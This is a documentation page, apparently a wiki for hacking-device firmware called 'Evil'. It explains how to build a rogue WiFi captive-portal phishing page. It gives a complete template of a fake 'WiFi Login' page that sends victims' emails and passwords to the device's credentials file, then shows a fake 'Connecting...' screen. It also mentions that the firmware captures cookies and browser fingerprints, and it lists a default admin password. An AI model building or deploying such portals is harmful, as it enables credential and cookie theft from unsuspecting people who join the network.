<h1>🧑‍💻 Build your own captive portal</h1>

<p>
A portal page is just an HTML file. Evil runs a WiFi access point with a catch-all DNS, so any client that
joins and opens a browser is redirected to the single page you selected. This guide covers the few rules a
page must follow to work on Evil, and gives a working template.
</p>

<hr>

<h2>✅ Prerequisites</h2>

<ol>
  <li>
    <strong>Put the file in <code>/evil/sites/</code> on the SD card.</strong> Any file ending in
    <code>.html</code> there shows up in the <strong>Portal &gt; Change Portal</strong> list. The default
    page is <code>normal.html</code>.
  </li>
  <li>
    <strong>Select it.</strong> On the device: <strong>Portal &gt; Change Portal</strong>, pick your file.
    Or from the web admin console: <code>http://192.168.4.1/setup-portal</code>. The choice is saved and the
    page is served on the next request.
  </li>
  <li>
    <strong>Make it fully self-contained.</strong> The device has <strong>no internet</strong> and serves
    only your one HTML file. Inline all CSS and JavaScript, and embed images as <code>data:</code> URIs.
    Any <code>&lt;script src&gt;</code>, external stylesheet or remote image will simply not load.
  </li>
  <li>
    <strong>Keep it reasonable in size.</strong> It is served from the SD card over the soft-AP, so very
    large pages (multi-hundred-KB) load slowly on phones. The built-in pages range from a few KB to a few
    hundred KB.
  </li>
</ol>

<hr>

<h2>🪪 How credential capture works</h2>

<p>
To hand data back to the device, make the browser request the device root with query parameters. The
built-in pages use a tiny helper:
</p>

<pre><code>function getFile(url) {
  var xhr = new XMLHttpRequest();
  xhr.open("GET", url, true);
  xhr.send();
}

getFile("http://192.168.4.1/?email=" + encodeURIComponent(email)
      + "&password=" + encodeURIComponent(password));
</code></pre>

<ul>
  <li>The device reads <code>email</code> (or <code>username</code> as a fallback) and <code>password</code>.</li>
  <li><strong>Both must be non-empty</strong>, otherwise nothing is saved.</li>
  <li>Captures are appended to <code>/evil/credentials.txt</code>:
    <pre><code>-- Email --
victim@example.com
-- Password --
hunter2</code></pre>
  </li>
  <li>The LED flashes on each capture.</li>
  <li>Read them in the web admin at <code>http://192.168.4.1/credentials</code> (login with
      <code>webpassword</code>, default <code>7h30th3r0n3</code>, set it in <code>config.txt</code>), or
      just open <code>credentials.txt</code> from the SD card.</li>
</ul>

<p>
Other channels the firmware understands: cookies via
<code>?cookies=...&amp;domain=...</code>. You can also reuse the credential fields to log arbitrary data
(the AutoInfoStealer page packs a browser fingerprint into the <code>password</code> field).
</p>

<hr>

<h2>📄 Template: a minimal working portal</h2>

<p>Save this as <code>/evil/sites/MyPortal.html</code>, then pick it in <strong>Change Portal</strong>.</p>

<pre><code>&lt;!DOCTYPE html&gt;
&lt;html lang="en"&gt;
&lt;head&gt;
  &lt;meta charset="UTF-8"&gt;
  &lt;meta name="viewport" content="width=device-width, initial-scale=1.0"&gt;
  &lt;title&gt;WiFi Login&lt;/title&gt;
  &lt;style&gt;
    body { font-family: Arial, sans-serif; background:#f3f3f3; display:flex;
           justify-content:center; align-items:center; height:100vh; margin:0; }
    .box { background:#fff; padding:24px; border-radius:10px; width:300px;
           box-shadow:0 4px 12px rgba(0,0,0,.15); }
    h2 { margin:0 0 14px; font-size:18px; }
    input { width:100%; padding:10px; margin:6px 0; box-sizing:border-box;
            border:1px solid #ccc; border-radius:6px; }
    button { width:100%; padding:10px; margin-top:10px; border:0; border-radius:6px;
             background:#1a73e8; color:#fff; font-size:15px; cursor:pointer; }
  &lt;/style&gt;
&lt;/head&gt;
&lt;body&gt;
  &lt;div class="box"&gt;
    &lt;h2&gt;Sign in to continue&lt;/h2&gt;
    &lt;input type="email" id="email" placeholder="Email"&gt;
    &lt;input type="password" id="password" placeholder="Password"&gt;
    &lt;button onclick="submitLogin()"&gt;Connect&lt;/button&gt;
  &lt;/div&gt;

  &lt;script&gt;
    function getFile(url) {
      var xhr = new XMLHttpRequest();
      xhr.open("GET", url, true);
      xhr.send();
    }
    function submitLogin() {
      var email = document.getElementById("email").value;
      var password = document.getElementById("password").value;
      if (!email || !password) return;
      getFile("http://192.168.4.1/?email=" + encodeURIComponent(email)
            + "&amp;password=" + encodeURIComponent(password));
      // optional: show a fake "connecting..." state or redirect
      document.body.innerHTML = "&lt;div class='box'&gt;&lt;h2&gt;Connecting...&lt;/h2&gt;&lt;/div&gt;";
    }
  &lt;/script&gt;
&lt;/body&gt;
&lt;/html&gt;
</code></pre>

<hr>

<h2>🧪 Test it</h2>

<ol>
  <li>Copy the file to <code>/evil/sites/</code> on the SD card (or upload it from the web admin,
      <code>/uploadhtmlfile</code>).</li>
  <li>Start the Captive Portal module and select your page in <strong>Change Portal</strong>.</li>
  <li>Join the AP from a phone or laptop; the portal should pop up.</li>
  <li>Submit the form, then check <code>/credentials</code> in the web admin or
      <code>credentials.txt</code> on the SD card.</li>
</ol>

<p>
Tip: during development you can also upload and switch pages live from the admin console
(<code>http://192.168.4.1/</code>, protected by <code>webpassword</code>) without pulling the SD card.
</p>

<hr>

<p align="center"><sub>See also: <a href="Portal-Pages">the catalog of built-in portal pages</a> and
<a href="Captive-Portal-Management">Captive Portal Management</a>.</sub></p>
